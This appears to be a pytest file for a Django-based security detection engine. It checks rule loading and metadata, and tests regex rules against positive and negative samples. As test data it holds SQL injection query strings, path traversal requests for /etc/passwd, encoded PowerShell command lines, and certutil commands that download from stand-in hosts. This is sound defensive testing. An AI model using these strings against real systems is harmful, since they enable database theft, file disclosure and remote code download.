from io import StringIO
from pathlib import Path

from django.core.management import call_command

from events.detection.rules import load_rules

RULES_DIR = Path(__file__).parents[2] / "rules"
SQLI_POSITIVE_PATHS = [
    "/products?id=1%20UNION%20SELECT%20username,password%20FROM%20users",
    "/products?id=1+union+select+1,2,3",
    "/login?user=admin%27--",
    "/item?id=1%20OR%201=1",
    "/item?id=1%27%20OR%20%271%27=%271",
    "/q?x=1;SELECT%20SLEEP(5)",
    "/q?x=information_schema.tables",
]
SQLI_NEGATIVE_PATHS = [
    "/products?id=42",
    "/blog/how-to-select-a-union-job",
    "/docs/sql-intro.html",
    "/search?q=select+a+color",
]
TRAVERSAL_POSITIVE_PATHS = [
    "/../../../../etc/passwd",
    "/files?name=..%2f..%2f..%2fetc%2fpasswd",
    "/download?f=%2e%2e%2f%2e%2e%2fwindows%2fwin.ini",
    "/x?p=..%5c..%5cboot.ini",
    "/a/..%252f..%252fetc/passwd",
]
TRAVERSAL_NEGATIVE_PATHS = [
    "/files/my..notes.txt",
    "/images/a..b.png",
    "/about",
]


def test_real_rules_load_and_have_expected_ids():
    rules = load_rules(RULES_DIR)

    assert {
        "LNX-001",
        "LNX-002",
        "LNX-003",
        "LNX-004",
        "LNX-005",
        "WEB-001",
        "WEB-002",
        "WEB-003",
        "PHY-001",
        "PHY-002",
        "PHY-003",
        "PHY-004",
        "PHY-005",
        "PHY-006",
        "PHY-007",
        "XDM-001",
        "XDM-002",
        "WIN-001",
        "WIN-002",
        "WIN-003",
        "WIN-004",
        "WIN-005",
        "WIN-006",
        "WIN-007",
        "WIN-008",
        "WIN-009",
        "FW-001",
        "FW-002",
    }.issubset({rule.id for rule in rules})


def test_all_physical_rules_have_required_metadata_and_no_attack_mapping():
    rules = {
        rule.id: rule
        for rule in load_rules(RULES_DIR)
        if rule.id.startswith(("PHY-", "XDM-"))
    }

    expected_physical_ids = {
        "PHY-001",
        "PHY-002",
        "PHY-003",
        "PHY-004",
        "PHY-005",
        "PHY-006",
        "PHY-007",
        "XDM-001",
        "XDM-002",
    }
    assert expected_physical_ids <= set(rules)
    for rule in rules.values():
        assert rule.description
        assert rule.false_positives
        assert 2 <= len(rule.recommendations) <= 4
        assert "physical" in rule.tags
        assert rule.attack is None


def test_check_rules_lists_all_builtin_rules():
    output = StringIO()

    call_command("check_rules", stdout=output)

    rule_lines = output.getvalue().splitlines()[2:]
    listed_ids = {line.split()[0] for line in rule_lines if line.strip()}
    assert len(listed_ids) >= 27
    assert {
        "LNX-001",
        "LNX-002",
        "LNX-003",
        "LNX-004",
        "LNX-005",
        "WEB-001",
        "WEB-002",
        "WEB-003",
        "PHY-001",
        "PHY-002",
        "PHY-003",
        "PHY-004",
        "PHY-005",
        "PHY-006",
        "PHY-007",
        "XDM-001",
        "XDM-002",
        "WIN-001",
        "WIN-002",
        "WIN-003",
        "WIN-004",
        "WIN-005",
        "WIN-006",
        "WIN-007",
        "WIN-008",
        "WIN-009",
        "FW-001",
        "FW-002",
    }.issubset(listed_ids)


def test_gateway_scan_silence_rule_uses_gateway_ip_for_both_steps():
    rule = next(
        rule
        for rule in load_rules(RULES_DIR)
        if rule.id == "XDM-002"
    )

    assert rule.type == "sequence"
    assert rule.source_types == ("firewall", "sensor")
    assert rule.group_names == ("gateway_ip",)
    assert rule.window_seconds == 600
    assert rule.suppress_seconds == 1800
    assert rule.severity == "high"
    assert {"physical", "cross-domain"} <= set(rule.tags)
    assert rule.steps[0].source_types == ("firewall",)
    assert rule.steps[0].count == 15
    assert rule.steps[0].group_by == ("dst_ip",)
    assert rule.steps[0].match({"action": "blocked"})
    assert rule.steps[1].source_types == ("sensor",)
    assert rule.steps[1].group_by == ("extra.gateway_ip",)
    assert rule.steps[1].match({"action": "heartbeat_missed"})


def test_new_rules_have_valid_metadata_and_recommendations():
    new_rule_ids = {
        "WIN-001",
        "WIN-002",
        "WIN-003",
        "WIN-004",
        "WIN-005",
        "WIN-006",
        "WIN-007",
        "WIN-008",
        "WIN-009",
        "FW-001",
        "FW-002",
    }
    rules = {
        rule.id: rule
        for rule in load_rules(RULES_DIR)
        if rule.id in new_rule_ids
    }

    assert new_rule_ids <= set(rules)
    for rule in rules.values():
        assert rule.description.strip()
        assert rule.false_positives.strip()
        assert 2 <= len(rule.recommendations) <= 4
        assert all(
            isinstance(recommendation, str)
            and recommendation.strip()
            and len(recommendation) < 250
            for recommendation in rule.recommendations
        )


def test_encoded_powershell_regex_positive_and_negative_examples():
    rules = {rule.id: rule for rule in load_rules(RULES_DIR)}
    matcher = rules["WIN-008"].match
    assert matcher is not None
    positive = [
        (
            r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
            "powershell.exe -NoProfile -EncodedCommand "
            "VwByAGkAdABlAC0ATwB1AHQAcAB1AHQAIAAnAGcAcgBpAGQAJwA=",
        ),
        (
            r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
            "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe "
            "-enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQA",
        ),
        (
            r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
            "powershell -e JABzACAAPQAgAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABJAE8A",
        ),
    ]
    negative = [
        (
            r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
            r"powershell.exe -NoProfile -File C:\scripts\backup.ps1",
        ),
        (
            r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
            "powershell -Command Get-Date",
        ),
        (
            r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
            "powershell.exe -ExecutionPolicy Bypass -File enc.ps1",
        ),
    ]

    for image, command_line in positive:
        assert matcher(
            {
                "action": "process_create",
                "host_or_device": "host-01",
                "user": "analyst",
                "extra": {"image": image, "command_line": command_line},
            }
        ), command_line
    for image, command_line in negative:
        assert not matcher(
            {
                "action": "process_create",
                "host_or_device": "host-01",
                "user": "analyst",
                "extra": {"image": image, "command_line": command_line},
            }
        ), command_line


def test_certutil_transfer_regex_positive_and_negative_examples():
    rules = {rule.id: rule for rule in load_rules(RULES_DIR)}
    matcher = rules["WIN-009"].match
    assert matcher is not None
    positive = [
        (
            r"C:\Windows\System32\certutil.exe",
            "certutil.exe -urlcache -f http://203.0.113.9/a.txt a.txt",
        ),
        (
            r"C:\Windows\System32\certutil.exe",
            "certutil -verifyctl -f -split http://example.test/x",
        ),
    ]
    negative = [
        (
            r"C:\Windows\System32\certutil.exe",
            r"certutil -hashfile C:\x.iso SHA256",
        ),
        (
            r"C:\Windows\System32\certutil.exe",
            "certutil -dump cert.cer",
        ),
    ]

    for image, command_line in positive:
        assert matcher(
            {
                "action": "process_create",
                "host_or_device": "host-01",
                "user": "analyst",
                "extra": {"image": image, "command_line": command_line},
            }
        ), command_line
    for image, command_line in negative:
        assert not matcher(
            {
                "action": "process_create",
                "host_or_device": "host-01",
                "user": "analyst",
                "extra": {"image": image, "command_line": command_line},
            }
        ), command_line


def test_web_sql_injection_regex_positive_and_negative_examples():
    rules = {rule.id: rule for rule in load_rules(RULES_DIR)}
    matcher = rules["WEB-002"].match
    assert matcher is not None

    for path in SQLI_POSITIVE_PATHS:
        assert matcher({"extra": {"path": path}}), path
    for path in SQLI_NEGATIVE_PATHS:
        assert not matcher({"extra": {"path": path}}), path


def test_web_directory_traversal_regex_positive_and_negative_examples():
    rules = {rule.id: rule for rule in load_rules(RULES_DIR)}
    matcher = rules["WEB-003"].match
    assert matcher is not None

    for path in TRAVERSAL_POSITIVE_PATHS:
        assert matcher({"extra": {"path": path}}), path
    for path in TRAVERSAL_NEGATIVE_PATHS:
        assert not matcher({"extra": {"path": path}}), path
